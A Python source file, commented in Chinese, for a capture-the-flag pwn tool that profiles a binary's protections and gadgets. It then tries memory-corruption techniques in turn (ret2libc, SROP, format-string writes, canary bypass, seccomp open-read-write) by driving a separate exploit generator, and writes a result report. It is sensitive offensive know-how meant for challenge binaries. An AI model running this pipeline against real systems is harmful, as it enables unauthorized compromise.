#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# pwnflow — 把 IntelPwn 侦察 + autoexp 生成/验证串成一条流水线
# 用法:
#   pwnflow ./pwn
#   pwnflow ./pwn --libc ./libc.so.6
#   pwnflow ./pwn --padding 72 --no-intelpwn
#   pwnflow ./pwn --remote node4.buuoj.cn:12345
# 输出: exploit_<名字>.py + pwnflow_<名字>.md
from pwn import *
import argparse, os, re, shutil, subprocess, sys, time

try:
    # seccomp 判定与结构化报告只写一份，见 pwnkit/（P1-17 收敛，§3.6）
    from pwnkit.seccomp import check_binary as _seccomp_check_binary
except ImportError:
    _seccomp_check_binary = None
try:
    from pwnkit import report as _report
    from pwnkit.models import Evidence as _Evidence, TestResult as _TestResult
    from pwnkit.report import capture_environment as _capture_environment
    from pwnkit.report import sha256_file as _sha256_file
except ImportError:
    _report = None

try:
    import resource
    resource.setrlimit(resource.RLIMIT_CORE, (0, 0))   # 不生成 core 文件
except Exception:
    pass

HERE = os.path.dirname(os.path.abspath(__file__))
# 优先用仓库/安装目录旁边的 autoexp.py，其次是旧布局 ~/tools；可用 AUTOEXP 覆盖
AUTOEXP = os.environ.get("AUTOEXP") or next(
    (p for p in (os.path.join(HERE, "autoexp.py"),
                 os.path.expanduser("~/tools/autoexp.py")) if os.path.exists(p)),
    os.path.join(HERE, "autoexp.py"))
INTELPWN = os.environ.get("INTELPWN", os.path.expanduser("~/tools/intelpwn/intelpwn.py"))
PY = sys.executable
# 注意：不要把 "flag" 放进来——名为 flag 的数据符号会被误认成 win 目标（NIT-2）
WIN_KEYS = ("win", "fun", "backdoor", "getshell", "callsystem", "shell")

def find_win(elf):
    for k in WIN_KEYS:
        for name in elf.symbols:
            if name.lower() == k:
                return name
    for name in elf.symbols:
        if any(k in name.lower() for k in WIN_KEYS):
            return name
    return None

def seccomp_blocked(binary):
    """返回 True=execve 被禁，False=放行，None=未知（工具缺失/输出无法解析）。

    判定实现在 pwnkit.seccomp（与 autoexp 共用一份，P1-17 收敛）；
    这里只保留旧的返回约定。pwnkit 缺失时明确提示并返回 None。
    """
    if _seccomp_check_binary is None:
        print("[!] 缺少 pwnkit/seccomp.py，seccomp 判定跳过（未知）")
        return None
    return _seccomp_check_binary(binary).execve_blocked

def recon(elf, binary, sc_blocked=None):
    funcs = list(elf.plt) if elf.plt else []
    if sc_blocked is True:
        print("[RECON] seccomp: execve blocked -> 需要 ORW（seccomp-orw）")
    elif sc_blocked is None:
        print("[RECON] seccomp: 未确认（seccomp-tools 不可用或输出无法解析），"
              "seccomp-orw 候选未加入")
    print(f"[RECON] {elf.arch}/{elf.bits}bit PIE={elf.pie} Canary={elf.canary} "
          f"NX={elf.nx} RELRO={elf.relro}")
    print(f"[RECON] PLT: {funcs}")

GADGETS = ["pop rdi; ret", "pop rsi; ret", "pop rdx; ret",
           "ret", "syscall", "pop rax; ret"]

# 模式 -> 尝试前必须有的 gadget；缺了直接跳过，不生成注定失败的脚本。
# srop 只记录不跳过：autoexp 自己会找 pop rax; syscall; ret，找不到时干净退出。
GADGET_REQUIREMENTS = {
    "ret2libc": ["pop rdi; ret"],
    "srop": ["pop rax; ret", "syscall"],
}

def _gadget_address(g):
    """从 ROP.find_gadget 的返回值里取地址（Gadget 对象 / int / 序列都兼容）。"""
    if g is None:
        return None
    if isinstance(g, int):
        return g
    addr = getattr(g, "address", None)
    if isinstance(addr, int):
        return addr
    try:
        return int(g[0])
    except Exception:
        return None

def _gadget_addr(rop, elf, name):
    """查一个 gadget 的地址，找不到返回 None。"""
    try:
        return _gadget_address(rop.find_gadget([i.strip() for i in name.split(";")]))
    except Exception:
        pass
    if name == "syscall":
        # ROP 搜索有时找不到 syscall，退到可执行段里找 0f 05 再反汇编确认
        try:
            for addr in elf.search(asm("syscall", arch=elf.arch), executable=True):
                if "syscall" in disasm(elf.read(addr, 2), vaddr=addr, arch=elf.arch):
                    return addr
        except Exception:
            pass
    return None

def gadget_inventory(elf, libc_elf=None):
    """查关键 gadget 在不在：binary 先查，libc（给了才查）后查。

    返回 {gadget 名: 地址或 None}。查不到不抛错，只记 None。
    """
    inv = {}
    try:
        rop = ROP(elf)
    except Exception:
        rop = None
    libc_rop = None
    if libc_elf is not None:
        try:
            libc_rop = ROP(libc_elf)
        except Exception:
            libc_rop = None
    for name in GADGETS:
        addr = _gadget_addr(rop, elf, name) if rop is not None else None
        if addr is None and libc_rop is not None:
            addr = _gadget_addr(libc_rop, libc_elf, name)
        inv[name] = addr
    return inv

def candidates(elf, libc, args, sc_blocked=False):
    """按优先级给出可尝试的模式，越前面越简单。

    返回 (cands, skipped)：cands 是 [(mode, extra)]；skipped 是
    [{mode, reason}]（gadget 预检跳过的与 ret2one_gadget 门控跳过的，
    供结构化报告用；终端只打印，不重复记）。
    """
    out = []
    skipped = []
    win = find_win(elf)
    if (args.write_addr is not None and args.write_value is not None
            and args.write_offset is not None):
        out.append(("fmt-write", [
            "--write-addr", hex(args.write_addr),
            "--write-value", hex(args.write_value),
            "--write-offset", str(args.write_offset),
            "--write-size", args.write_size,
            "--numbwritten", str(args.numbwritten),
            "--cmd", args.cmd, "--success", args.success,
            "--loader", args.loader, "--libdir", args.libdir,
        ]))
    # 显式给出菜单 + strlen 追加写参数时，优先走这条
    if (args.menu_first >= 0 and args.menu_second >= 0 and args.menu_exit >= 0
            and args.first_len and args.saved_rip_offset):
        extra = [
            "--menu-first", str(args.menu_first),
            "--menu-second", str(args.menu_second),
            "--menu-exit", str(args.menu_exit),
            "--first-len", hex(args.first_len),
            "--saved-rip-offset", hex(args.saved_rip_offset),
            "--first-prompt", args.first_prompt,
            "--second-prompt", args.second_prompt,
            "--cmd", args.cmd, "--success", args.success,
        ]
        if args.target_addr:
            extra += ["--target-addr", args.target_addr]
        elif win:
            extra += ["--symbol", win, "--target-offset", hex(args.target_offset)]
        if args.target_addr or win:
            out.append(("strlen-append", extra))
    if sc_blocked:
        out.append(("seccomp-orw", [
            "--orw-path", args.orw_path, "--max-input", str(args.max_input),
            "--loader", args.loader, "--libdir", args.libdir,
            "--success", args.success,
        ]))
    # Canary 题：需要人工给 padding（自动探测会被 canary 干扰）
    if elf.canary and not args.padding:
        print("[*] canary 模式需人工给 --padding，已跳过 canary 候选")
    if elf.canary and args.padding:
        if "fork" in (elf.plt or {}) and "read" in (elf.plt or {}) and win:
            out.append(("fork-canary", [
                "--symbol", win, "--loader", args.loader, "--libdir", args.libdir,
                "--canary-bytes", str(args.canary_bytes),
                "--junk-words", str(args.junk_words),
                "--success", args.success,
            ]))
        if elf.pie and "printf" in (elf.plt or {}):
            out.append(("canary-s-pie", [
                "--target-byte", args.target_byte,
                "--leak-prompt", args.leak_prompt,
                "--echo-prompt", args.echo_prompt,
                "--success", args.success,
            ]))
        elif win and "printf" in (elf.plt or {}):
            out.append(("canary-fmt", [
                "--symbol", win, "--success", args.success,
                "--leak-idx", str(args.leak_idx),
            ]))
        if args.libc and args.libc != "auto" and "puts" in (elf.plt or {}):
            try:
                if ROP(elf).find_gadget(["pop rdi", "ret"]):
                    out.append(("canary-ret2libc", [
                        "--libc", args.libc, "--leak-idx", str(args.leak_idx),
                        "--loader", args.loader, "--libdir", args.libdir,
                        "--success", args.success,
                    ]))
            except Exception:
                pass
            if "__stack_chk_fail" in (elf.got or {}):
                out.append(("canary-got", [
                    "--symbol", win, "--got-sym", args.got_sym,
                    "--fmt-idx", str(args.fmt_idx),
                    "--loader", args.loader, "--libdir", args.libdir,
                    "--success", args.success,
                ]))
    if not elf.pie and win:
        out.append(("ret2win", ["--symbol", win]))
    if not elf.pie:
        try:
            if ROP(elf).find_gadget(["pop rdi", "ret"]):
                # 没给 libc 时走本地库自动匹配
                out.append(("ret2libc", [] if libc else ["--libc", "auto"]))
        except Exception:
            pass
        # ret2one_gadget：libc 泄漏后直接跳 one gadget，不用 system；
        # 另一个 lane 在 autoexp 里加这个模式，这里只按约定调它
        # P2-4：没给 --libc 时静默跳过，不打印 [SKIP]（用户根本没要它）
        if libc and libc != "auto" and os.path.isfile(libc):
            if shutil.which("one_gadget"):
                # --libc 由 run_autoexp 统一追加（和 ret2libc 一样），这里不重复传
                out.append(("ret2one_gadget", []))
            else:
                print("[SKIP] ret2one_gadget: 需要安装 one_gadget（gem install one_gadget）")
                skipped.append({"mode": "ret2one_gadget",
                                "reason": "需要安装 one_gadget（gem install one_gadget）"})
        elif libc:
            print("[SKIP] ret2one_gadget: 需要 --libc（给一个 libc 文件）")
            skipped.append({"mode": "ret2one_gadget",
                            "reason": "需要 --libc（给一个 libc 文件）"})
        if "read" in (elf.got or {}) and "system" in (elf.got or {}):
            out.append(("ret2csu", []))
            # srop 与 ret2csu 同条件：autoexp 会自动找 pop rax; syscall，
            # 找不到时干净退出，不用提前传 --pop-rax/--syscall
            out.append(("srop", []))
    if elf.pie and "read" in (elf.plt or {}) and win:
        out.append(("pie-partial", ["--symbol", win]))
    if (elf.pie and "printf" in (elf.got or {})
            and elf.relro != "Full"):
        target = "system" if ("system" in (elf.plt or {}) or "system" in elf.symbols) else win
        if target:
            out.append(("pie-leak-fmt", [
                "--target-got", "printf", "--target-sym", target,
                "--success", args.success,
            ]))
    if args.win_idx and args.padding and win and "printf" in (elf.plt or {}):
        extra = [
            "--win-idx", str(args.win_idx), "--leak-prompt", args.leak_prompt,
            "--length-prompt", args.length_prompt,
            "--payload-prompt", args.payload_prompt,
            "--success", args.success,
        ]
        if args.guard_idx:
            extra += ["--guard-idx", str(args.guard_idx),
                      "--guard-offset", hex(args.guard_offset)]
        out.append(("fmt-leak-win", extra))
    if not elf.pie and "printf" in (elf.plt or {}) and "system" in (elf.plt or {}):
        out.append(("fmtstr", []))
    if (elf.bits == 32 and (args.libc or args.libc_ver) and args.libc != "auto"
            and "printf" in (elf.got or {}) and "system" not in (elf.plt or {})):
        libc_args = (["--libc", args.libc] if args.libc
                     else ["--libc-ver", args.libc_ver])
        out.append(("fmt-libc32", libc_args + [
            "--loader", args.loader,
            "--libdir", args.libdir, "--success", args.success,
        ]))
    # gadget 预检：缺必需 gadget 的候选直接跳过（srop 只记录，不跳过）
    req_modes = [m for m, _ in out if m in GADGET_REQUIREMENTS]
    if req_modes:
        libc_elf = None
        if libc and libc != "auto":
            try:
                if os.path.isfile(libc):
                    libc_elf = ELF(libc, checksec=False)
            except Exception:
                libc_elf = None
        inv = gadget_inventory(elf, libc_elf)
        print("[GADGET] " + " ".join(
            "%s=%s" % (g, ("0x%x" % a) if a is not None else "缺")
            for g, a in inv.items()))
        kept = []
        for mode, extra in out:
            req = GADGET_REQUIREMENTS.get(mode)
            if req and mode != "srop":
                missing = [g for g in req if inv.get(g) is None]
                if missing:
                    print(f"[SKIP] {mode}: 缺 {', '.join(missing)}")
                    skipped.append({"mode": mode,
                                    "reason": f"缺 {', '.join(missing)}"})
                    continue
            kept.append((mode, extra))
        out = kept
    return out, skipped

def run_autoexp(binary, mode, extra, libc, padding, out, loader="", libdir="", libc_ver=""):
    """跑一次 autoexp；返回 (ok, text, align, cmd_str, exit_code)。

    cmd_str 与 exit_code 供结构化报告（TestResult 的 command / exit_code）
    用；ok 只认 autoexp 自己的"本地 PASS"。
    """
    if not os.path.exists(AUTOEXP):
        return False, f"[DIAG] 缺少工具：没找到 autoexp.py（{AUTOEXP}）；用 AUTOEXP=/path/to/autoexp.py 指定", None, "", None
    cmd = [PY, AUTOEXP, binary, "--mode", mode, "--out", out, "--run"] + extra
    if libc:
        cmd += ["--libc", libc]
    if libc_ver:
        cmd += ["--libc-ver", libc_ver]
    if loader:
        cmd += ["--loader", loader]
    if libdir:
        cmd += ["--libdir", libdir]
    if mode not in ("fmtstr", "fmt-libc32", "pie-leak-fmt", "strlen-append", "fmt-write"):
        cmd += ["--padding", str(padding)] if padding else ["--auto-pad"]
    cmd_str = " ".join(cmd)
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=600)
    except subprocess.TimeoutExpired:
        return False, "[DIAG] 超时：autoexp 600s 未结束", None, cmd_str, None
    text = r.stdout + r.stderr
    ok = "本地 PASS" in text
    m = re.search(r"\[OK\] (?:align|delta|fmt offset)=(\d+)", text)
    return ok, text, (int(m.group(1)) if m else None), cmd_str, r.returncode

def run_intelpwn(binary, libc):
    """可选：IntelPwn 侦察报告，不采用它生成的脚本。"""
    if not os.path.exists(INTELPWN):
        return f"[未安装] 没找到 IntelPwn（{INTELPWN}），跳过侦察；它不在本仓库内，可加 --no-intelpwn 关闭"
    cmd = [PY, INTELPWN, "analyze", binary, "--no-exploit"]
    if libc:
        cmd += ["--libc", libc]
    try:
        r = subprocess.run(cmd, capture_output=True, text=True, timeout=300)
    except subprocess.TimeoutExpired:
        return "[超时] IntelPwn 300s 未结束"
    return (r.stdout + r.stderr)

def build_patched_path(binary):
    """_patched 副本路径：<原二进制>_patched。"""
    return binary + "_patched"

def patchelf_cmds(patched, ld, libdir):
    """patchelf 命令：分两次跑（pwninit #297 的教训）。

    先 --set-rpath，再 --set-interpreter；一次调用里同时改两项，
    失败时难以定位是哪一步坏的。
    """
    return [
        ["patchelf", "--set-rpath", libdir, patched],
        ["patchelf", "--set-interpreter", ld, patched],
    ]


def patchelf_cmd(patched, ld, libdir):
    """返回两条 patchelf 命令拼成的 shell 串（只用于打印手动命令）。"""
    return " && ".join(" ".join(c) for c in patchelf_cmds(patched, ld, libdir))


def _remove_quietly(path):
    try:
        os.remove(path)
    except OSError:
        pass

def find_loader_near_libc(libc):
    """在 libc 旁边找 ld 文件（ld-linux-x86-64.so.2 / ld-linux.so.2 / ld.so / ld-*.so）。"""
    d = os.path.dirname(os.path.abspath(libc))
    for name in ("ld-linux-x86-64.so.2", "ld-linux.so.2", "ld.so"):
        p = os.path.join(d, name)
        if os.path.isfile(p):
            return p
    try:
        for name in sorted(os.listdir(d)):
            if name.startswith("ld-") and name.endswith(".so"):
                p = os.path.join(d, name)
                if os.path.isfile(p):
                    return p
    except OSError:
        pass
    return None

def prepare_patched(binary, libc, loader):
    """_patched 准备阶段。

    条件：--libc 给了一个 libc 文件，且 --loader 给了（或 libc 旁边有 ld）。
    返回 (patched 路径或 None, 说明行)。成功时复制二进制并跑 patchelf；
    任何一步失败都不报错退出，只返回原因、继续用原二进制。
    顺序（P2-8）：先检查 patchelf 是否存在，再复制——失败不留残留副本；
    patchelf 分两次调用（先 --set-rpath，再 --set-interpreter，pwninit #297）；
    失败时打印手动命令（NIT-3）并删掉残留副本。
    每次运行都重新拷一份干净的原二进制（NIT-6，见 README-autoexp.md）。
    """
    if not libc or libc == "auto" or not os.path.isfile(libc):
        return None, "[*] _patched: 跳过（需要 --libc 给一个 libc 文件）"
    ld = loader if (loader and os.path.isfile(loader)) else find_loader_near_libc(libc)
    if not ld:
        return None, "[*] _patched: 跳过（需要 --loader，或 libc 旁边放一个 ld 文件）"
    patched = build_patched_path(binary)
    libdir = os.path.dirname(os.path.abspath(libc))
    manual = patchelf_cmd(patched, ld, libdir)
    if shutil.which("patchelf") is None:
        return None, ("[*] _patched: 未找到 patchelf，手动跑："
                      + manual + "；继续用原二进制")
    try:
        shutil.copy2(binary, patched)
    except OSError as e:
        return None, f"[*] _patched: 复制失败（{e}），继续用原二进制"
    for cmd in patchelf_cmds(patched, ld, libdir):
        try:
            r = subprocess.run(cmd, capture_output=True, text=True, timeout=60)
        except Exception as e:
            _remove_quietly(patched)
            return None, (f"[*] _patched: patchelf 没跑起来（{e}），手动跑："
                          + manual + "；残留副本已删，继续用原二进制")
        if r.returncode != 0:
            err = (r.stderr or "").strip().splitlines()
            detail = err[0][:120] if err else f"exit={r.returncode}"
            _remove_quietly(patched)
            return None, (f"[*] _patched: patchelf 失败（{detail}），手动跑："
                          + manual + "；残留副本已删，继续用原二进制")
    return patched, (f"[+] _patched: 已生成 {patched}"
                     f"（interpreter={ld}，rpath={libdir}），后续试验用这个副本")

def main():
    ap = argparse.ArgumentParser(description="IntelPwn + autoexp 组合流水线")
    ap.add_argument("binary")
    ap.add_argument("--libc")
    ap.add_argument("--libc-ver", default="",
                    help="按版本从 libc-offsets.json 选 libc（如 2.31-0ubuntu9.9）")
    ap.add_argument("--padding", type=int)
    ap.add_argument("--remote", help="host:port（只写进报告，本地验证照常）")
    ap.add_argument("--no-report", action="store_true",
                    help="不写 reports/ 下的结构化运行记录")
    ap.add_argument("--no-intelpwn", action="store_true")
    ap.add_argument("--target-byte", default="0x3f", help="canary-s-pie 的目标低字节")
    ap.add_argument("--success", default="", help="非 shell 题的成功字符串")
    ap.add_argument("--leak-prompt", default="Input your Name:")
    ap.add_argument("--echo-prompt", default="Hello ")
    ap.add_argument("--leak-idx", type=int, default=0)
    ap.add_argument("--got-sym", default="__stack_chk_fail")
    ap.add_argument("--fmt-idx", type=int, default=7)
    ap.add_argument("--junk-words", type=int, default=3)
    ap.add_argument("--canary-bytes", type=int, default=3)
    ap.add_argument("--orw-path", default="/flag")
    ap.add_argument("--max-input", type=lambda x: int(x, 0), default=0)
    ap.add_argument("--loader", default="", help="32 位题的 ld-linux.so.2")
    ap.add_argument("--libdir", default="", help="ld 的 --library-path")
    ap.add_argument("--write-addr", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 目标地址")
    ap.add_argument("--write-value", type=lambda x: int(x, 0), default=None,
                    help="fmt-write: 写入值")
    ap.add_argument("--write-offset", type=int, default=None,
                    help="fmt-write: 格式串参数下标")
    ap.add_argument("--write-size", default="byte",
                    help="fmt-write/fmtstr: byte/short/int/long")
    ap.add_argument("--numbwritten", type=int, default=0,
                    help="fmt-write/fmtstr: numbwritten")
    ap.add_argument("--win-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 win 的 %%N$p 下标")
    ap.add_argument("--guard-idx", type=int, default=0,
                    help="fmt-leak-win: 泄漏 guard 的 %%N$p 下标")
    ap.add_argument("--guard-offset", type=lambda x: int(x, 0), default=0,
                    help="fmt-leak-win: buf 到 guard 槽的偏移")
    ap.add_argument("--length-prompt", default="",
                    help="fmt-leak-win: 长度输入前的提示")
    ap.add_argument("--payload-prompt", default="",
                    help="fmt-leak-win: payload 输入前的提示")
    ap.add_argument("--menu-first", type=int, default=-1,
                    help="strlen-append: 第一次 read 前的菜单数字")
    ap.add_argument("--menu-second", type=int, default=-1,
                    help="strlen-append: 第二次 read 前的菜单数字")
    ap.add_argument("--menu-exit", type=int, default=-1,
                    help="strlen-append: 退出循环的菜单数字")
    ap.add_argument("--first-len", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 第一次 read 的长度")
    ap.add_argument("--saved-rip-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: buf 到 saved RIP 的偏移")
    ap.add_argument("--target-addr", default="",
                    help="strlen-append: 目标地址（如 0x40072b）")
    ap.add_argument("--target-offset", type=lambda x: int(x, 0), default=0,
                    help="strlen-append: 符号+偏移")
    ap.add_argument("--first-prompt", default="",
                    help="strlen-append: 第一次 read 前的提示")
    ap.add_argument("--second-prompt", default="",
                    help="strlen-append: 第二次 read 前的提示")
    ap.add_argument("--cmd", default="id; echo __PWNED__",
                    help="strlen-append: 起 shell 后执行的命令")
    args = ap.parse_args()
    if args.remote:
        parts = args.remote.split(":")
        if len(parts) != 2 or not parts[0] or not parts[1].isdigit():
            ap.error("--remote 必须是 host:port（如 node4.buuoj.cn:12345），port 为数字")

    elf = ELF(args.binary, checksec=False)
    # 试点：elfio 解析画像挂到结构化报告（只加、不改行为；pwnkit/elfio
    # 缺失或 profile() 出错时静默跳过，绝不能让本次运行失败）
    elf_profile = None
    try:
        from pwnkit.elfio import profile as _elfio_profile
        elf_profile = _elfio_profile(args.binary)
    except Exception:
        elf_profile = None
    sc_blocked = seccomp_blocked(args.binary)
    recon(elf, args.binary, sc_blocked)
    name = os.path.basename(args.binary)
    out = f"exploit_{name}.py"
    report = f"pwnflow_{name}.md"

    # 结构化运行记录（pwnkit.report；只新增 JSON 产物，不改终端输出）
    run = None
    env_profile = None
    if _report is not None and not args.no_report:
        try:
            env_profile = _capture_environment(HERE)
            run = _report.start_run(name, {
                "binary": args.binary, "libc": args.libc,
                "libc_ver": args.libc_ver, "padding": args.padding,
                "remote": args.remote, "seccomp_blocked": sc_blocked,
            }, reports_dir=os.path.join(HERE, "reports"))
        except Exception as e:
            print(f"[!] 结构化报告启动失败（{e}），继续跑流水线")
            run = None
    try:
        sample_sha = _sha256_file(args.binary)
    except Exception:
        sample_sha = None

    intel = ""
    intel_report = None
    if not args.no_intelpwn and not os.path.exists(INTELPWN):
        print(f"[1/3] 未安装 IntelPwn（{INTELPWN}），跳过侦察；需要时用 --no-intelpwn 显式关闭")
    elif not args.no_intelpwn:
        print("[1/3] IntelPwn 侦察中 ...")
        intel = run_intelpwn(args.binary, args.libc)
        intel_report = f"pwnflow_{name}.intelpwn.txt"
        with open(intel_report, "w") as f:
            f.write(intel)
        for line in intel.splitlines():
            if "EXPLOITABLE" in line or "padding" in line.lower():
                print("  " + line.strip()[:120])

    cands, skipped_cands = candidates(elf, args.libc, args, sc_blocked is True)
    # _patched 准备（NIT-4）：只有在有候选时才做，避免空候选时白跑一次
    patched, target_binary = None, args.binary
    if cands:
        patched, patched_note = prepare_patched(args.binary, args.libc, args.loader)
        print(patched_note)
        target_binary = patched or args.binary
    print(f"[2/3] 候选路线: {[c[0] for c in cands] or '无'}")
    if run is not None:
        run.config["candidates"] = [c[0] for c in cands]
        run.config["skipped_candidates"] = skipped_cands
    results, used, align = [], None, None
    removed_stale = False
    for mode, extra in cands:
        print(f"[3/3] 尝试 {mode} ...")
        # 各候选共用同一个 --out：记下尝试前的文件状态，失败后删掉本次
        # 生成的残留脚本，避免被误当成可用 exploit（之前成功跑出的
        # 脚本若本次没被重写，不动它）
        before = os.path.getmtime(out) if os.path.exists(out) else None
        t0 = time.time()
        ok, text, a, cmd_str, code = run_autoexp(
            target_binary, mode, extra, args.libc, args.padding, out,
            loader=args.loader, libdir=args.libdir, libc_ver=args.libc_ver)
        elapsed = time.time() - t0
        results.append((mode, ok, a))
        if run is not None:
            diag = [l for l in text.splitlines()
                    if l.startswith("[DIAG]") or l.startswith("[HINT]")]
            rel = (os.path.relpath(target_binary, HERE)
                   if os.path.abspath(target_binary).startswith(os.path.abspath(HERE))
                   else target_binary)
            ev = [_Evidence(
                content=f"{mode} {'PASS' if ok else 'FAIL'}",
                source=target_binary, method="run",
                environment=env_profile.to_dict() if env_profile else {},
                logs={"command": cmd_str, "exit_code": code,
                      "output_ref": "log.txt",
                      "duration_s": round(elapsed, 1)}).to_dict()]
            if elf_profile is not None:
                ev.append(_Evidence(
                    content=(f"elfio BinaryProfile: {elf_profile.arch}/"
                             f"{elf_profile.bits}bit PIE={elf_profile.is_pie} "
                             f"sha256={elf_profile.sha256}"),
                    source=args.binary, method="elfio",
                    environment=env_profile.to_dict() if env_profile else {},
                    logs={"profile": elf_profile.to_dict()}).to_dict())
            run.record(_TestResult(
                sample=rel,
                sample_sha256=sample_sha,
                environment=env_profile.to_dict() if env_profile else {},
                command=cmd_str,
                expected="本地 PASS",
                actual=("本地 PASS（exit %s）" % code if ok else
                        (diag[0][:200] if diag else "未通过")),
                exit_code=code,
                duration_s=round(elapsed, 1),
                verdict="PASS" if ok else "FAIL",
                evidence=ev,
            ))
            run.log(f"== {mode} {'PASS' if ok else 'FAIL'} ==\n" + text)
        if ok:
            used, align = mode, a
            print(f"  -> {mode} PASS (align/delta={a})")
            break
        print(f"  -> {mode} 未通过")
        if os.path.exists(out) and (before is None
                                    or os.path.getmtime(out) != before):
            try:
                os.remove(out)
                removed_stale = True
            except OSError:
                pass
        shown = False
        for line in text.splitlines():
            if line.startswith("[DIAG]") or line.startswith("[HINT]"):
                print("    " + line.strip())
                shown = True
        if not shown and text.strip() and len(text.strip().splitlines()) <= 3:
            # 短失败消息（如工具缺失/超时）没有 DIAG/HINT 前缀时也原样打印
            for line in text.strip().splitlines():
                print("    " + line.strip())

    if not used and patched:
        print("[*] _patched 全失败，原二进制未重跑，可手工试")

    with open(report, "w") as f:
        f.write(f"# pwnflow: {name}\n\n")
        f.write("| 项目 | 值 |\n|---|---|\n")
        f.write(f"| 架构 | {elf.arch}/{elf.bits} |\n| PIE | {elf.pie} |\n")
        f.write(f"| Canary | {elf.canary} |\n| NX | {elf.nx} |\n| RELRO | {elf.relro} |\n")
        f.write(f"| 目标二进制 | {target_binary}{'（_patched 副本）' if patched else ''} |\n\n")
        f.write("| 尝试 | 结果 | 相位 |\n|---|---|---|\n")
        for mode, ok, a in results:
            f.write(f"| {mode} | {'PASS' if ok else 'FAIL'} | {a if a is not None else '-'} |\n")
        f.write("\n")
        if used:
            f.write(f"结论：`{used}` 本地 PASS，脚本 `{out}`。\n\n")
            f.write("```bash\n")
            if args.remote:
                host, port = args.remote.split(":")
                f.write(f"ALIGN={align} HOST={host} PORT={port} python3 {out} {target_binary}\n")
            else:
                f.write(f"python3 {out} {target_binary}\n")
            f.write("```\n")
        else:
            if intel_report:
                f.write(f"结论：当前模式都未通过，看 `{intel_report}` 和 DIAG 输出。\n")
            else:
                f.write("结论：当前模式都未通过，看 DIAG 输出。\n")
            if patched:
                f.write("注意：_patched 副本全失败，原二进制未重跑，可手工试。\n")
            if removed_stale:
                f.write(f"注意：失败候选生成的 `{out}` 已删除，避免误用。\n")

    print(f"[+] 报告: {report}")
    if run is not None:
        try:
            run_dir = _report.finish(run)
            print(f"[+] 结构化报告: {run_dir}")
        except Exception as e:
            print(f"[!] 结构化报告写失败（{e}）")
    sys.exit(0 if used else 1)

if __name__ == "__main__":
    main()
